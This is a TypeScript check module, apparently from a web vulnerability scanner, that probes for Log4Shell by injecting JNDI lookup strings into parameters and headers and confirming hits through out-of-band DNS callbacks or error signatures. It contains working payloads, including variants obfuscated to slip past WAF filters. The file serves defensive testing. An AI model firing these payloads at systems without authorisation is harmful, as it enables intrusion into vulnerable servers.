import { continueWith, defineCheck, done, Severity } from "engine";

import { extractParameters, type Parameter } from "../../utils";
import { keyStrategy } from "../../utils/key";
import { createOobProvider } from "../../services/oob";
import { pollEventsSince, type OobProviderFactory } from "../../services/oob/types";
import { Tags } from "../tags";

type InjectionTarget =
  | { kind: "parameter"; param: Parameter }
  | { kind: "header"; headerName: string };

type State = {
  targets: InjectionTarget[];
  targetIndex: number;
  payloadIndex: number;
  host: string;
  oob: boolean;
};

// JNDI payloads parameterised by the OOB callback host. The obfuscated variants
// survive naive WAF/keyword filters. `ldap`/`dns` both force a DNS resolution
// of the callback host, which the OOB provider observes.
const PAYLOAD_TEMPLATES: Array<(host: string) => string> = [
  (host) => `\${jndi:ldap://${host}/x}`,
  (host) => `\${jndi:dns://${host}/x}`,
  (host) => `\${\${lower:j}ndi:\${lower:l}dap://${host}/x}`,
  (host) => `\${\${::-j}\${::-n}\${::-d}\${::-i}:\${::-l}\${::-d}\${::-a}\${::-p}://${host}/x}`,
];

const INJECTABLE_HEADERS = [
  "User-Agent",
  "Referer",
  "X-Forwarded-For",
  "X-Api-Version",
  "X-Request-Id",
  "Origin",
  "Accept-Language",
];

const ERROR_SIGNATURES = [
  "log4j", "Log4j", "JndiLookup", "InitialContext", "JndiManager",
  "org.apache.logging.log4j", "NamingException", "javax.naming",
];

function targetLabel(target: InjectionTarget): string {
  return target.kind === "parameter" ? `parameter '${target.param.name}'` : `header '${target.headerName}'`;
}

export function createLog4ShellCheck(providerFactory: OobProviderFactory = createOobProvider) {
  return defineCheck<State>(({ step }) => {
    step("build", (state, context) => {
      const targets: InjectionTarget[] = [];
      for (const param of extractParameters(context)) targets.push({ kind: "parameter", param });
      for (const headerName of INJECTABLE_HEADERS) targets.push({ kind: "header", headerName });
      if (targets.length === 0) return done({ state });
      return continueWith({ nextStep: "health", state: { ...state, targets, targetIndex: 0, payloadIndex: 0 } });
    });

    step("health", async (state, context) => {
      const motor = context.config.motor;
      if (motor === undefined) return continueWith({ nextStep: "probe", state: { ...state, oob: false, host: "" } });
      try {
        const provider = await providerFactory(motor.oob);
        const healthy = await provider.healthCheck(provider.zone);
        if (healthy) {
          const host = provider.createUniqueHost("log4shell", "log4shell");
          return continueWith({ nextStep: "probe", state: { ...state, oob: true, host } });
        }
      } catch {
        // provisioning failed — fall back to in-band signatures
      }
      return continueWith({ nextStep: "probe", state: { ...state, oob: false, host: "" } });
    });

    step("probe", async (state, context) => {
      if (state.targetIndex >= state.targets.length) return done({ state });
      const target = state.targets[state.targetIndex];
      if (target === undefined) return done({ state });
      if (state.payloadIndex >= PAYLOAD_TEMPLATES.length) {
        return continueWith({ nextStep: "probe", state: { ...state, targetIndex: state.targetIndex + 1, payloadIndex: 0 } });
      }

      // A per-target label on the callback host attributes the hit.
      const callbackHost = state.oob ? `t${state.targetIndex}.${state.host}` : "127.0.0.1";
      const payload = PAYLOAD_TEMPLATES[state.payloadIndex]!(callbackHost);
      const label = targetLabel(target);

      let spec;
      if (target.kind === "parameter") {
        spec = target.param.inject(target.param.value + payload);
      } else {
        spec = context.target.request.toSpec();
        spec.setHeader(target.headerName, payload);
      }

      try {
        const { request, response } = await context.sdk.requests.send(spec);

        if (state.oob) {
          const motor = context.config.motor!;
          const provider = await providerFactory(motor.oob);
          const events = await pollEventsSince(
            provider, motor.oob, provider.zone, Date.now() - 5000,
            (event) => event.hostname === callbackHost || event.hostname.endsWith(`.${state.host}`),
          );
          if (events.length > 0) {
            return done({
              findings: [{
                name: `Log4Shell (CVE-2021-44228) in ${label}`,
                description:
                  `A unique JNDI callback was received after injecting a Log4j lookup via ${label}, confirming ` +
                  `server-side evaluation of attacker-controlled \`\${jndi:...}\` — remote code execution.\n\n` +
                  `**Payload:**\n\`\`\`\n${payload}\n\`\`\`\n\nCallback host: ${callbackHost}\nRequest ID: ${request.getId()}`,
                severity: Severity.CRITICAL,
                validationStatus: "validated",
                correlation: { requestID: request.getId(), locations: [] },
              }],
              state,
            });
          }
        }

        const body = response?.getBody()?.toText() ?? "";
        const sig = ERROR_SIGNATURES.find((signature) => body.includes(signature));
        if (sig !== undefined) {
          return done({
            findings: [{
              name: `Potential Log4Shell (in-band signal) in ${label}`,
              description:
                `A Log4j/JNDI error signature (\`${sig}\`) surfaced after injecting a lookup via ${label}. This ` +
                `indicates Log4j is in the request path but does not, on its own, prove code execution. Confirm ` +
                `with an out-of-band callback.\n\n**Payload:**\n\`\`\`\n${payload}\n\`\`\``,
              severity: Severity.HIGH,
              validationStatus: "suspected",
              correlation: { requestID: request.getId(), locations: [] },
            }],
            state,
          });
        }
      } catch {
        // network error — continue
      }

      return continueWith({ nextStep: "probe", state: { ...state, payloadIndex: state.payloadIndex + 1 } });
    });

    return {
      metadata: {
        id: "log4shell",
        name: "Log4Shell (CVE-2021-44228)",
        description:
          "Confirms Log4j JNDI injection via a unique OOB callback (parameters and headers); falls back to in-band signatures as a candidate",
        type: "active",
        tags: [Tags.LOG4J, Tags.RCE, Tags.INJECTION],
        severities: [Severity.CRITICAL, Severity.HIGH],
        aggressivity: { minRequests: 1, maxRequests: "Infinity" },
      },
      dedupeKey: keyStrategy().withHost().withPort().withPath().build(),
      initState: () => ({ targets: [], targetIndex: 0, payloadIndex: 0, host: "", oob: false }),
      when: () => true,
    };
  });
}

export default createLog4ShellCheck();
